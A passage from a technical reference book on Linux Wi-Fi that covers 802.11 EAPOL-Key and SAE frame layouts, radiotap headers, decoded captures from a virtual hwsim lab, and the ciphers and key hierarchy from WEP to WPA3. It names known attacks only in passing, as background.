| 6 | 0x0040 | Install / TxRx | install PTK (pairwise) / Tx+Rx (group) |
| 7 | 0x0080 | Key ACK | a reply is expected (AP→STA messages) |
| 8 | 0x0100 | Key MIC | the MIC field is present/valid |
| 9 | 0x0200 | Secure | both sides now hold the keys |
| 10 | 0x0400 | Error | MIC failure report (TKIP countermeasure) |
| 11 | 0x0800 | Request | STA requests a handshake/rekey |
| 12 | 0x1000 | Encrypted Key Data | Key Data is wrapped (NIST key-wrap) |
| 13 | 0x2000 | SMK Message | |

Wireshark exposes these as `wlan_rsna_eapol.keydes.key_info.*` and, helpfully,
derives the message number: `wlan_rsna_eapol.keydes.msgnr == 1..4`.

### 8.6.4 The four messages and the GTK rekey

```text
Authenticator (AP)                         Supplicant (STA)
  both hold PMK (from PSK/SAE/802.1X)
  1. EAPOL-Key: Key Info = Pairwise+ACK
     ANonce, no MIC, Key Data may hold PMKID  ------------>
                     <------  2. EAPOL-Key: Pairwise+MIC, SNonce,
                              Key Data = STA's RSNE; STA derives PTK
  3. EAPOL-Key: Pairwise+Install+ACK+MIC+Secure,
     ANonce again, Key Data = GTK(+IGTK)KDE,
     encrypted (Encrypted Key Data=1)  ------------------->
                     <------  4. EAPOL-Key: Pairwise+MIC+Secure,
                              empty Key Data; both install the PTK
  data flows encrypted with CCMP/GCMP
```

Message numbers map to Key Info flags: **msg1** ACK, no MIC; **msg2** MIC, no
ACK; **msg3** Install+ACK+MIC+Secure+encrypted Key Data (carries the GTK);
**msg4** MIC+Secure, empty. The **Key Data** carries **KDEs** (Key Data
Elements: a `00-0F-AC` OUI + type + data) — the **GTK KDE**, **IGTK KDE** (the
BIP integrity group key when PMF is on), **PMKID KDE**, and an embedded RSNE.
The standalone **group-key handshake** (GTK rekey) is a 2-message EAPOL-Key
exchange (Group+ACK then Group+MIC) reusing this frame with Key Type = group.

- **Capturing msgs 1–2 (or the PMKID in msg1)** is enough for an *offline*
  dictionary attack on a weak WPA2 PSK — the basis of §18; SAE (WPA3) defeats
  this because the PMK is not derivable from the handshake.
- **Wireshark / how it shows.** `eapol`; `wlan_rsna_eapol.keydes.msgnr==1..4`;
  Key Data KDEs under `wlan_rsna_eapol.keydes.data`. All four are plain Data
  frames with EtherType 0x888E, visible even on a protected network (they
  precede key installation).

### 8.6.5 PMF (802.11w): BIP, the MMIE and SA Query

**Protected Management Frames** authenticate and encrypt a subset of management
frames — crucially Deauthentication, Disassociation and robust Action frames —
so the classic deauth attack (§18) stops working. Two mechanisms appear in the
frames:

- **BIP (Broadcast/Integrity Protocol)** protects *group-addressed* robust
  management frames. The sender appends a **Management MIC Element (MMIE,
  ID 76)**: a Key ID, a 6-octet Packet Number (replay protection), and the MIC
  (BIP-CMAC-128 → `WLAN_CIPHER_SUITE_AES_CMAC`, or BIP-GMAC/CMAC-256). The IGTK
  (delivered as a KDE in handshake msg3) is the BIP key.
- **Unicast** robust management frames are protected like data: encrypted with
  the PTK (CCMP/GCMP), carrying the CCMP header and `wlan.fc.protected==1`.
- **SA Query (§8.2.8, category 8).** If a station that the AP thinks is
  associated sends an (unprotected) association request, the AP challenges it
  with a protected SA Query; a spoofer cannot answer, defeating the
  association/deauth spoof.

Wireshark: `wlan.mmie.*` (`wlan.mmie.keyid`, `wlan.mmie.ipn`, `wlan.mmie.mic`);
protected unicast management shows `wlan.fc.protected==1` with a CCMP parameters
tree. PMF presence is advertised by the RSNE MFPC/MFPR bits (§8.5.6).

### 8.6.6 SAE commit/confirm field layout

SAE runs in Authentication frames (algorithm 3, §8.2.6) *before* association,
across two messages each direction:

```text
 SAE Commit (auth seq 1):
  Auth Alg=3 | Auth Seq=1 | Status | Group(2) | [Anti-Clogging Token] |
             Scalar (len = group order) | FFE/Commit-Element (2× coord)
 SAE Confirm (auth seq 2):
  Auth Alg=3 | Auth Seq=2 | Status | Send-Confirm(2) | Confirm (hash, 32/48)
```

The **Group** is a registered finite cyclic group (e.g. 19 = ECP NIST P-256,
20 = P-384, 21 = P-521). Under **H2E** (§8.5.8) the status/token handling changes
and the group list may be carried in a container; the scalar and element sizes
follow the group. On success both sides hold the PMK and proceed to the 4-way
handshake (§8.6.4). Wireshark: `wlan.fixed.sae.group`, `wlan.fixed.sae.scalar`,
`wlan.fixed.sae.element`, `wlan.fixed.sae.send_confirm`,
`wlan.fixed.sae.confirm`.

## 8.7 The radiotap header (capture-time metadata)

![Figure 8.7: the radiotap header a monitor interface prepends](diagrams/ch08-radiotap.svg)

In **monitor mode** the driver prepends a **radiotap** pseudo-header to every
captured frame, describing *how it was received* (or, for injection, how to
transmit it — §8.7.3). radiotap is **not** an 802.11 field; it exists only in the
capture and is stripped before the frame hits the air. Chapter 17 covers putting
a card into monitor mode and reading radiotap live; here is the byte format and
the common fields.

### 8.7.1 Header format and the present bitmap

```text
 bytes: 1          1       2        4           (4 each)         ...
       +----------+-------+--------+-----------+----------------+--------+
       |it_version|it_pad |it_len  |it_present |[ext present    | aligned|
       |  = 0     |       |(total) |(bitmap)   | words if bit31]| fields |
       +----------+-------+--------+-----------+----------------+--------+
```

All little-endian. `it_present` is a bitmap of which fields follow; **bit 31**
set means another 32-bit present word follows (field numbering continues at 32,
64…). Fields appear **in bit-number order**, each **naturally aligned** (padding
inserted as needed), with lengths implied by the field type. `it_len` lets a
parser skip straight to the 802.11 frame even if it does not understand every
field. Wireshark: `radiotap.version`, `radiotap.length`, `radiotap.present.*`.

### 8.7.2 Common fields

Bit numbers and names from `ieee80211_radiotap.h` (`IEEE80211_RADIOTAP_*`):

| Bit | Field | Size | Meaning / units |
|---|---|---|---|
| 0 | TSFT | u64 | MAC timestamp (µs) |
| 1 | Flags | u8 | see below |
| 2 | Rate | u8 | legacy rate in 500 kbps units |
| 3 | Channel | u16+u16 | frequency (MHz) + channel flags |
| 5 | dBm Antenna Signal | s8 | RSSI in dBm |
| 6 | dBm Antenna Noise | s8 | noise in dBm |
| 11 | Antenna | u8 | antenna index |
| 14 | RX flags | u16 | bad PLCP, etc. |
| 15 | TX flags | u16 | injection flags (§8.7.3) |
| 19 | MCS | 3×u8 | known/flags/MCS index (HT) |
| 20 | A-MPDU status | u32+… | A-MPDU reference + flags (§8.4.3) |
| 21 | VHT | known(2)+flags+… | VHT bandwidth, MCS, NSS |
| 22 | timestamp | u64+… | precise timestamp |
| 23 | HE | 6×u16 | HE PPDU data (MCS, BW, GI, BSS color) |
| 24 | HE-MU | | HE MU-MIMO/OFDMA info |
| 33/34 | U-SIG / EHT | | 802.11be (Wi-Fi 7) PHY info |

**Flags (bit 1)** values (`IEEE80211_RADIOTAP_F_*`): `0x01` during CFP, `0x02`
short preamble, `0x04` WEP, `0x08` fragmentation, `0x10` **FCS present at end**,
`0x20` data padding, `0x40` **bad FCS**. **Channel flags** carry the band and
modulation (`IEEE80211_CHAN_*`): `0x0020` CCK, `0x0040` OFDM, `0x0080` 2 GHz,
`0x0100` 5 GHz, `0x0400` dynamic CCK-OFDM.

- **How it shows in Wireshark.** The `radiotap` protocol tree; the useful survey
  fields are `radiotap.dbm_antsignal`, `radiotap.channel.freq`,
  `radiotap.datarate`, and `radiotap.mcs.index`/`radiotap.vht.*`/`radiotap.he.*`
  for the PHY. `radiotap.flags.badfcs==1` filters corrupt frames.
- **Lab caveat (§8.9).** On **mac80211_hwsim** the PHY is emulated, so
  `radiotap` **rate and signal are synthetic** — hwsim reports a fixed/default
  RSSI and rate, not a measured one. Channel and flags are real; MCS/VHT/HE
  detail depends on the emulated rate. True-PHY-only fields (A-MPDU delimiters,
  real RSSI, HE/EHT PHY capture) are **spec-only** here and labelled as such.

### 8.7.3 TX radiotap for injection

For injection, user space prepends a radiotap header requesting *how* to
transmit: a **Rate** or **MCS** field to pick the modulation, and **TX flags**
(bit 15, `IEEE80211_RADIOTAP_F_TX_*`): `0x0008` no-ACK (don't wait/retransmit),
`0x0010` no-seqno (driver assigns), `0x0004`/`0x0002` RTS/CTS protection. mac80211
honours these on a SoftMAC monitor interface and puts the frame on the air.
Chapter 17 shows the actual injection path (aireplay-ng, Scapy, raw sockets);
this chapter only documents the header the injector must build.

## 8.8 Master map: frame/IE → capture → filter → radiotap

Where each structure is seen, the Wireshark display filter, and whether a
monitor/radiotap capture is needed. The per-type "how to intercept" is one line;
the tooling is Chapter 17 (do not re-teach it here).

| Structure | Where captured | Wireshark filter | Monitor/radiotap |
|---|---|---|---|
| Any MAC header | monitor only (managed shows Ethernet) | `wlan` | yes; radiotap prefix |
| Beacon | monitor, any channel | `wlan.fc.type_subtype==0x08` | yes |
| Probe Req/Resp | monitor | `==0x04` / `==0x05` | yes |
| Authentication (incl. SAE) | monitor | `==0x0b`, `wlan.fixed.auth.alg==3` | yes |
| (Re)Assoc Req/Resp | monitor | `==0x00..0x03` | yes |
| Deauth / Disassoc | monitor | `==0x0c` / `==0x0a` | yes |
| Action (BA/SA Query/BTM/FTM) | monitor | `==0x0d`, `wlan.fixed.category_code` | yes |
| RTS/CTS/ACK | monitor | `==0x1b/0x1c/0x1d` | yes |
| BlockAckReq / BlockAck | monitor | `==0x18` / `==0x19` | yes |
| PS-Poll / Trigger | monitor | `==0x1a` / `==0x12` | yes |
| Data / QoS Data | monitor (encrypted) or managed (as eth) | `wlan.fc.type==2` | monitor for 802.11 hdr |
| A-MSDU / A-MPDU | monitor | `wlan_aggregate`, `radiotap.ampdu.reference` | yes |
| EAPOL 4-way | monitor **or** managed (EtherType 0x888E) | `eapol`, `…keydes.msgnr` | either |
| IEs (SSID/RSN/HT/…) | inside mgmt frames | `wlan.tag`, `wlan.rsn.*`, `wlan.ssid` | yes |
| MMIE / PMF | monitor | `wlan.mmie`, `wlan.fc.protected==1` | yes |
| radiotap itself | monitor only | `radiotap` | is the capture header |

**How to intercept, per type (pointers to Chapter 17):**

- **Management/control frames** never reach a `managed` interface; capture them
  on a **monitor vif** tuned to the AP's channel (Ch.17.1). A Beacon/Probe/Auth/
  Assoc/Deauth survey is a channel-locked `tcpdump`/`tshark` with the filters
  above (Annex B.8).
- **Data frames** on a managed interface arrive as decrypted Ethernet (no 802.11
  header); to see the 802.11 header, QoS Control, encryption and aggregation you
  need monitor mode (Ch.17.1). Payloads stay encrypted unless you hold the keys.
- **The EAPOL handshake** is the exception: it is plain EtherType 0x888E and is
  visible on **either** a managed capture of the local link or a monitor capture
  of the air (Ch.17) — which is why handshake capture needs no decryption.
- **Injection** (deauth, handshake forcing, crafted IEs) uses a monitor vif plus
  a TX radiotap header (§8.7.3); the mechanics and ethics are Chapter 17/18.

## 8.9 Real captures from the lab

The frames in this chapter were captured on the book's virtual lab — Linux
7.3.8 booted under virtme-ng with **mac80211_hwsim** (no radio hardware). A
**WPA3-SAE** `hostapd` AP (`lab-wpa3`, channel 6, PMF required) and a
`wpa_supplicant` station run on two virtual radios while a third radio in
**monitor** mode captures the air; `examples/frames/run.sh` drives the whole run
and writes the decoded output to `results/frames-*.txt` with a small sample
pcapng in `examples/frames/samples/frames-sample.pcapng`. The *capture
mechanics* (monitor vif, `tcpdump`/`tshark`, radiotap) are Chapter 17; this
section only shows the decoded frames. Reproduce with:

```sh
examples/frames/run.sh        # boots the VM, captures, decodes
tshark -r examples/frames/samples/frames-sample.pcapng -V   # browse it
```

**What one run looks like** (`tshark -z io,phs`): 233 frames — 213 Beacons,
26 QoS Data, 10 Data, 4 SAE Authentication, 4 EAPOL-Key, 4 (PMF-protected)
Action, 1 Probe Request, 1 Probe Response, 1 Association Request, 1 Association
Response, 1 Deauthentication.

### 8.9.1 A real Beacon (hex + IEs)

Radiotap + the start of the Beacon, straight from the sample (frame 2):

```text
0000  00 00 1a 00 2f 48 00 00 60 00 4b 00 00 00 00 00   radiotap: v0,len=26,
0010  00 02 85 09 a0 00 e2 00                           present=0x0000482f
      -- 802.11 beacon starts at offset 0x1a --
      80 00 00 00 ff ff ff ff ff ff 02 00 00 00 00 00   FC=0x0080(beacon),Dur=0,
      02 00 00 00 00 00 20 01                           DA/SA/BSSID, Seq=0x0120
      4b 00 00 00 00 00 64 00 11 04                     TSF, BI=0x0064, Cap=0x0411
      00 08 6c 61 62 2d 77 70 61 33                     SSID IE: id0 len8 "lab-wpa3"
```

`tshark -V` resolves the Capability `0x0411` to ESS + Privacy + Short Slot Time,
and the RSN element to group **CCMP**, pairwise **CCMP**, AKM **SAE (SHA-256)**,
RSN Capabilities **0x00cc** — the MFPC and MFPR bits both set, i.e. **PMF
required** (§8.5.6). This is exactly the WPA3 fingerprint Chapter 18 keys on.
Full decode: `results/frames-beacon.txt`.

### 8.9.2 SAE Authentication (commit and confirm)

The four Authentication frames (subtype 0x0b, algorithm 3) are the real SAE
exchange before association:

```text
seq 1 (Commit):  Status 0x007e (SAE uses hash-to-element), Group 19 (ECP P-256),
                 Scalar 9c9820e9…f4f8, Finite Field Element 45660033…
seq 2 (Confirm): Status 0x0000, Send-Confirm 1, Confirm 76b6d84b…028a
```

Status `0x7e` (126) is SAE **H2E** (§8.2.4/§8.5.8); Group 19 matches §8.6.6.
Full decode: `results/frames-auth-sae.txt`.

### 8.9.3 The EAPOL 4-way handshake (all four)

All four EAPOL-Key frames ride QoS Data with EtherType 0x888E and are visible in
the clear. The real Key Information words and key data:

```text
msg1  Key Info 0x0088  Pairwise+ACK            ANonce, MIC=0, Key Data = PMKID KDE
msg2  Key Info 0x0108  Pairwise+MIC            SNonce, Key Data = STA RSNE
msg3  Key Info 0x13c8  Pairwise+Install+ACK+   ANonce, encrypted Key Data =
                       MIC+Secure+Encrypted      GTK KDE (dd14 00-0f-ac:1 …)
msg4  Key Info 0x0308  Pairwise+MIC+Secure     empty Key Data
```

Note the **Key Descriptor Version = 0** (AKM-defined / AEAD) that modern SAE uses
instead of the old HMAC-SHA1 version 2, and msg3's **Encrypted Key Data** bit
wrapping the GTK. Wireshark derives `wlan_rsna_eapol.keydes.msgnr == 1..4`
directly. Full decode: `results/frames-eapol-4way.txt`.

### 8.9.4 QoS Data, Action and Deauth

- **QoS Data (0x28):** the `ping -Q 0xb8` traffic shows QoS Control `0x0007`
  (TID 7, voice), CCMP-encrypted body, and the synthetic radiotap below. Decode:
  `results/frames-qos-data.txt`.
- **Action (0x0d):** every Action frame in the run is **PMF-protected**
  (`wlan.fc.protected==1`) — a live demonstration of §8.6.5: on a WPA3 network
  the robust Action frames between AP and STA are encrypted with the PTK, so a
  sniffer sees only the CCMP header. Decode: `results/frames-action.txt`.
- **Deauthentication (0x0c):** the AP's broadcast deauth with **Reason Code 2**
  (previous authentication no longer valid). Decode: `results/frames-deauth.txt`.

### 8.9.5 What is synthetic, and what is spec-only here

mac80211_hwsim emulates the PHY, so some capture fields are **not measured**:

- **radiotap rate and signal are synthetic.** Every frame reports **Data Rate
  1.0 Mb/s** and **Antenna Signal −30 dBm** — fixed hwsim defaults, not a real
  modulation or RSSI. The **Channel** (2437 MHz / ch 6) and **Flags** are real.
  Treat RSSI/rate from hwsim as placeholders; on real hardware these are the
  genuine PPDU parameters of §8.7.2.
- **No ACK / RTS / CTS / Block Ack appear.** hwsim acknowledges frames inside
  the module, so the control-plane handshake is not delivered to the monitor
  interface. RTS/CTS/ACK/BA (§8.3) are therefore **spec-only** in this lab.
- **A-MPDU delimiters, HE/EHT PHY capture and true MCS/VHT/HE radiotap** need a
  real PHY and are **spec-only** here (§8.4.3, §8.7.2); the frames themselves
  (QoS Data, the IEs advertising HE/EHT) are real, only the on-air PHY framing
  is emulated.

Everything else — the frame headers, every management subtype, the IEs, the SAE
exchange, the EAPOL handshake, PMF protection — is a genuine decode of traffic
the real 7.3.8 `mac80211`/`cfg80211` stack put on the virtual medium.


# 9. Security: WEP to WPA3

![Figure 9.1: the WPA2/WPA3 key hierarchy, KDFs and derived keys](diagrams/ch09-security.svg)

Wi-Fi security is a stack of cryptography bolted onto a broadcast medium where
every frame is, physically, readable by anyone in range. This chapter is the
cryptographic reference for that stack on Linux: the **ciphers and primitives**
and their exact key/IV/MIC sizes, the **key hierarchy and KDFs** that turn a
passphrase or an EAP session into per-packet keys, the **cryptography inside the
handshakes** (4-way, SAE, OWE), and — the part that is specific to this book —
**how the Linux kernel and user space actually implement all of it**.

Sections 9.1–9.7 give the generational narrative (and keep the section anchors
that other chapters cite). Sections 9.8 onward are the deep reference: the cipher
internals (9.8), the key hierarchy and KDFs (9.9), SAE (9.10), OWE (9.11),
802.1X/EAP (9.12), Fast Transition (9.13), the Linux implementation (9.14), how
to observe the negotiated crypto (9.15), and what to require in 2026 (9.16).

Cross-references: Chapter 8 owns the on-the-wire layout of the RSNE (§8.5.6),
RSNXE (§8.5.8), the EAPOL-Key descriptor and KDEs (§8.6), the MMIE/BIP fields
(§8.6.5) and the SAE commit/confirm fields (§8.6.6) — this chapter points there
rather than redrawing frames. Chapter 10 owns the mac80211 key plumbing (§10.6.6);
Chapter 18 owns the attacks and CVEs (KRACK, Dragonblood, FragAttacks, Kr00k,
BlastRADIUS) — cited here, explained there. The config/sysctl chapter owns the
operational knobs beyond the crypto settings shown in §9.16.

## 9.1 The generations at a glance

**The threat model.** The adversary can passively capture every frame, inject
forged frames, replay, and stand between station and AP (a rogue/evil-twin AP).
A Wi-Fi security scheme must therefore provide, at minimum: **confidentiality**
and **integrity** of data frames, **replay protection**, **mutual proof of a
shared credential without disclosing it**, **fresh per-session keys**, and — since
802.11w — **integrity of management frames**. WEP provided almost none of these;
WPA3 provides all of them plus **forward secrecy** and **offline-dictionary
resistance**.

**Certification vs. amendment.** "WPA", "WPA2" and "WPA3" are **Wi-Fi Alliance
certification programs**; the underlying mechanisms are **IEEE 802.11
amendments**. WPA2 is the certification of **802.11i** (the *Robust Security
Network*, RSN), folded into the base standard (IEEE 802.11-2020, clause 12).
"PMF" is the certification of **802.11w**. WPA3 and *Enhanced Open* (OWE) are
Wi-Fi Alliance programs layered on the same 802.11 clause-12 machinery (SAE is in
the standard; OWE is RFC 8110, referenced by the certification).

| Scheme | Year | Auth (AKM) | Data cipher | Mgmt protection | Status |
|---|---|---|---|---|---|
| **Open** | 1997 | none | none | none | legacy; use only via OWE |
| **WEP** | 1999 | Open/Shared static key | RC4 + CRC-32 | none | **broken**; never use |
| **WPA / TKIP** | 2003 | PSK or 802.1X | TKIP (RC4 + Michael) | none | deprecated; WEP stopgap |
| **WPA2 / CCMP** | 2004 | PSK or 802.1X | **AES-CCMP-128** | optional PMF (802.11w) | widespread; KRACK-patched |
| **WPA3-Personal** | 2018 | **SAE** | CCMP-128 / GCMP-256 | **PMF required** | current target |
| **WPA3-Enterprise** | 2018 | 802.1X (+Suite-B-192) | CCMP / **GCMP-256** | **PMF required** | current target |
| **OWE / Enhanced Open** | 2018 | OWE (unauthenticated ECDH) | CCMP / GCMP | **PMF required** | encryption w/o password |

**Timeline.** 1997 original 802.11 (WEP) · 2001 FMS breaks WEP (§18) · 2003 WPA
(TKIP) as an interim fix · 2004 802.11i / WPA2 (CCMP) · 2009 802.11w (PMF) ·
2012 802.11ac era adds GCMP, CCMP-256, BIP-GMAC and Suite-B · 2017 KRACK forces a
global patch of the 4-way handshake · 2018 WPA3 (SAE), OWE and SAE-H2E · 2019
Dragonblood prompts Hash-to-Element · 2020 FragAttacks · 2024 BlastRADIUS. The
live targets in 2026 are WPA3-SAE-H2E and WPA3-Enterprise-192; everything older
is a compatibility concession (§9.16).

## 9.2 Personal vs Enterprise

- **Personal (PSK / SAE).** A pre-shared passphrase is the root credential. In
  WPA2 it becomes the PMK directly (PBKDF2, §9.9); in WPA3 it feeds **SAE**
  (§9.10), which yields a PMK with forward secrecy and no offline-crackable
  handshake. Everyone shares one secret.
- **Enterprise (802.1X / EAP).** Each user authenticates to a **RADIUS** server
  through an **EAP** method; the PMK is derived per session from the EAP **MSK**
  (§9.12). The AP is the *authenticator*, the station the *supplicant* (hence
  `wpa_supplicant`), the RADIUS server the *authentication server*.

Common EAP methods: **EAP-TLS** (mutual certificates, strongest),
**PEAP-MSCHAPv2** and **EAP-TTLS** (server cert + inner credential), **EAP-PWD**
(password-authenticated, Dragonfly-based), **EAP-SIM/AKA** (carrier). Details and
the Suite-B-192 profile are in §9.12.

![Figure 9.2: 802.1X/EAP enterprise authentication through a RADIUS server](diagrams/seq-eap.svg)

## 9.3 WEP, and why it died

WEP encrypts each frame with **RC4** keyed by a **24-bit IV** prepended to a
static shared key (40-bit → `WLAN_KEY_LEN_WEP40` = 5 bytes, or 104-bit →
`WEP104` = 13 bytes; the on-air IV field is `IEEE80211_WEP_IV_LEN` = 4 octets:
3-octet IV + 1-octet Key ID). Integrity is a **CRC-32 ICV**
(`IEEE80211_WEP_ICV_LEN` = 4), which is *linear* and forgeable.

Three fatal flaws: the 24-bit IV space is tiny and **repeats** (keystream reuse);
CRC-32 is not a cryptographic MAC, so bits can be flipped predictably; and RC4's
key schedule **leaks key bytes** when keyed with a public IV concatenated to a
fixed key (FMS, KoreK, PTW — §18.10.1). Capturing enough frames, or injecting to
force traffic, recovers the key in minutes. **Treat a WEP-only network as open.**

On Linux the implementation is `net/mac80211/wep.c`. RC4 itself is no longer a
kernel crypto-API cipher: the standalone `arc4`/`ecb(arcfour)` skcipher was
removed, and mac80211 now calls the lightweight **`lib/crypto` arc4** directly —
the `libarc4` module, which in the lab appears as `libarc4 ... 1 mac80211`
(§9.15). WEP's only remaining purpose is to explain everything that came after.

## 9.4 WPA2: RSN and CCMP

802.11i defined the **Robust Security Network (RSN)**, advertised in the **RSNE**
(§8.5.6). The passphrase or EAP session yields the **Pairwise Master Key (PMK)**;
the **4-way handshake** (§9.5) derives a fresh **Pairwise Transient Key (PTK)**
per association and distributes a **Group Temporal Key (GTK)** for
broadcast/multicast. Data is protected with **AES-CCMP-128**: AES in **CCM** mode
(counter mode for confidentiality + CBC-MAC for integrity) with a **48-bit Packet
Number (PN)** for replay protection and an 8-octet MIC (§9.8). WPA2 is still
sound *with CCMP, PMF enabled, a strong passphrase, and the KRACK patch*; its
weaknesses are the crackable PSK handshake (§18.10.5) and optional-by-default PMF.

## 9.5 The 4-way handshake

![Figure 9.3: the WPA2/WPA3 4-way handshake deriving the PTK](diagrams/seq-4way.svg)

```text
Authenticator (AP)                         Supplicant (STA)
  both already hold the PMK (from PSK / SAE / 802.1X / OWE)
  1. EAPOL-Key (ANonce) ------------------->
                          <---------------- 2. EAPOL-Key (SNonce, MIC)
       both now have ANonce+SNonce+MACs  ->  derive the PTK
  3. EAPOL-Key (install PTK, GTK/IGTK, MIC) ->
                          <---------------- 4. EAPOL-Key (ACK, MIC)
       both install the PTK; encrypted data flows
```

**The cryptography.** After message 2 both ends know `ANonce`, `SNonce` and both
MAC addresses, and derive the PTK with the 802.11 **PRF** keyed by the PMK:

```text
PTK = PRF-X(PMK, "Pairwise key expansion",
            min(AA,SA) | max(AA,SA) | min(ANonce,SNonce) | max(ANonce,SNonce))
```

The PTK is split into **KCK | KEK | TK** (§9.9). KCK keys the **EAPOL-Key MIC**
that authenticates messages 2–4 (and proves PMK possession *without sending it*);
KEK encrypts the GTK/IGTK KDEs carried in message 3; TK is the data cipher key.
The PRF is **HMAC-SHA1** for WPA2 PSK/802.1X, **HMAC-SHA256** or **-SHA384** for
the newer AKMs (§9.9) — the lab log below shows `PTK derivation using PRF(SHA1)`.

Message 1 may carry a **PMKID**; capturing message 1–2 (or just the PMKID) lets
an attacker mount an *offline* dictionary attack on a weak WPA2 PSK — the basis of
§18.10.5. The EAPOL-Key frame and KDE wire layout are in §8.6; the mac80211 side
of installing PTK/GTK is §10.6.6.

## 9.6 WPA3 and PMF

WPA3 fixes WPA2's two structural weaknesses:

- **SAE (Simultaneous Authentication of Equals, "Dragonfly").** Replaces the
  direct PSK→PMK step with a password-authenticated key exchange run in
  Authentication frames *before* association (§8.6.6). A captured exchange can
  **no longer** be dictionary-attacked offline, and each session gets **forward
  secrecy**. The output PMK then drives the ordinary 4-way handshake. Full
  treatment in §9.10.
- **PMF (802.11w, Protected Management Frames).** Authenticates and encrypts
  robust management frames — crucially **Deauthentication/Disassociation** — so
  the classic deauth attack (§18.2) stops working. Group-addressed robust
  management frames are protected by **BIP** (§9.8); unicast ones ride the PTK.
  PMF is **required** in WPA3 and at 6 GHz, optional in WPA2.

**Transition modes.** "WPA2/WPA3 mixed" and "OWE transition" keep legacy clients
working but reopen the downgrade door (§18.10.7); a **WPA3-only, PMF-required**
network is the hardened target (§9.16).

## 9.7 WPS: convenient and dangerous

**Wi-Fi Protected Setup** lets a user join with an 8-digit PIN or a push button.
The PIN is validated in **two halves** and the last digit is a checksum, so an
online brute force needs only ~11,000 attempts (Reaver), and weak nonce
generation enables the offline **Pixie-Dust** attack (§18.5). WPS adds no value
to SAE and is a liability: **disable WPS** on any network you control.

## 9.8 The ciphers and primitives in detail

Every size below is taken from the kernel's `include/linux/ieee80211.h`
(`WLAN_KEY_LEN_*`, `IEEE80211_*_LEN`) and the cipher-suite selectors from the same
header (`WLAN_CIPHER_SUITE_*`, OUI `00-0F-AC`), verified against IEEE 802.11-2020
clause 12. The Linux data-path implementations are in `net/mac80211/`.

### 9.8.1 WEP — RC4 + CRC-32

Key 40/104-bit; 24-bit IV (4-octet on-air field incl. Key ID); CRC-32 ICV
(4 octets); no replay protection; integrity forgeable. `net/mac80211/wep.c`,
RC4 via `lib/crypto` (`libarc4`). Suite `00-0F-AC:1` (WEP-40), `:5` (WEP-104).
Dead (§9.3, §18.10.1).

### 9.8.2 TKIP — RC4 with per-packet mixing + Michael

TKIP was the firmware-upgradable WEP replacement: still RC4, but with a
**per-packet key-mixing** function (so no two packets share an RC4 key), a
**48-bit TKIP Sequence Counter (TSC)** for replay protection, and the **Michael**
MIC for integrity.

- Key material `WLAN_KEY_LEN_TKIP` = **32 octets**: 128-bit temporal encryption
  key + two 64-bit Michael keys (Tx and Rx).
- IV/header `IEEE80211_TKIP_IV_LEN` = 8; ICV `IEEE80211_TKIP_ICV_LEN` = 4
  (CRC-32, kept for legacy); `MICHAEL_MIC_LEN` = 8.
- Michael is deliberately weak (a 2^20-level forgery exists), so TKIP mandates
  **countermeasures**: on two MIC failures within 60 s the station deauthenticates
  and rekeying is suspended for 60 s.
- Linux: `net/mac80211/tkip.c` + `net/mac80211/michael.c`; RC4 via `libarc4`.
  Suite `00-0F-AC:2`. Deprecated — disabling TKIP is mandatory hardening (§9.16);
  its weaknesses are §18.10.2.

### 9.8.3 CCMP — AES-CCM (CCMP-128 and CCMP-256)

CCMP is the WPA2/WPA3 baseline: **AES in CCM mode** (CTR for confidentiality +
CBC-MAC for integrity) over the frame body, with the MAC header fields bound in as
**Additional Authenticated Data (AAD)** and a **nonce** built from the PN, the
transmitter address and priority.

| Variant | Key | PN | MIC | Header | Suite |
|---|---|---|---|---|---|
| CCMP-128 | `WLAN_KEY_LEN_CCMP` = 16 | 6 (48-bit) | `CCMP_MIC_LEN` = 8 | `CCMP_HDR_LEN` = 8 | `00-0F-AC:4` |
| CCMP-256 | `WLAN_KEY_LEN_CCMP_256` = 32 | 6 | `CCMP_256_MIC_LEN` = 16 | 8 | `00-0F-AC:10` |

The 48-bit PN is a monotonically increasing per-key counter: the receiver drops
any frame whose PN it has already seen (replay protection; the KRACK attack,
§18.10.4, abused *reinstallation* that resets this PN). Linux:
`net/mac80211/aes_ccm.c`, which calls the kernel crypto API transform
**`ccm(aes)`** (seen as `ccm_base(ctr-aes-lib,cbcmac-aes-lib)` in the lab,
§9.15). CCMP-256 pairs with WPA3 high-security profiles.

### 9.8.4 GCMP — AES-GCM (GCMP-128 and GCMP-256)

GCMP uses **AES in GCM mode** (CTR + the GHASH universal hash), which is far
faster than CCM at high throughput and is the cipher of choice for 802.11ac/ax/be
and **WPA3-Enterprise-192**.

| Variant | Key | PN | MIC | Header | Suite |
|---|---|---|---|---|---|
| GCMP-128 | `WLAN_KEY_LEN_GCMP` = 16 | 6 (48-bit) | `GCMP_MIC_LEN` = 16 | `GCMP_HDR_LEN` = 8 | `00-0F-AC:8` |
| GCMP-256 | `WLAN_KEY_LEN_GCMP_256` = 32 | 6 | 16 | 8 | `00-0F-AC:9` |

Note GCM's MIC is **16 octets** even for the 128-bit variant. Linux:
`net/mac80211/aes_gcm.c` → crypto API **`gcm(aes)`**. (GCM nonce reuse is
catastrophic; the 48-bit PN plus per-session keys keep nonces unique — this is
also why Kr00k's all-zero TK, §18.10.10, was so damaging.)

### 9.8.5 BIP — management-frame protection (802.11w)

PMF protects *group-addressed* robust management frames with **BIP**, which
appends a **Management MIC Element (MMIE, ID 76)** carrying a Key ID, a 6-octet
IPN (replay) and the MIC (§8.6.5). Unicast robust management frames are protected
like data (CCMP/GCMP under the PTK). Four BIP variants, keyed by the **IGTK**
(and, for beacon protection, the **BIGTK**):

| BIP variant | Primitive | Key | MIC | PN | Suite | Linux |
|---|---|---|---|---|---|---|
| BIP-CMAC-128 | AES-CMAC | `AES_CMAC` = 16 | `CMAC_128_MIC_LEN` = 8 | 6 | `00-0F-AC:6` | `aes_cmac.c` |
| BIP-CMAC-256 | AES-CMAC | `BIP_CMAC_256` = 32 | `CMAC_256_MIC_LEN` = 16 | 6 | `00-0F-AC:13` | `aes_cmac.c` |
| BIP-GMAC-128 | AES-GMAC | `BIP_GMAC_128` = 16 | `GMAC_MIC_LEN` = 16 | 6 | `00-0F-AC:11` | `aes_gmac.c` |
| BIP-GMAC-256 | AES-GMAC | `BIP_GMAC_256` = 32 | 16 | 6 | `00-0F-AC:12` | `aes_gmac.c` |

`net/mac80211/aes_cmac.c` uses crypto API **`cmac(aes)`**; `aes_gmac.c` uses the
GHASH/GMAC path. The group management cipher is advertised in the RSNE's Group
Management Cipher field (§8.5.6) and configured with `group_mgmt_cipher` (§9.16).
**Beacon protection** (802.11 BIGTK) extends BIP to beacons, defeating forged-CSA
and spoofed-beacon attacks.

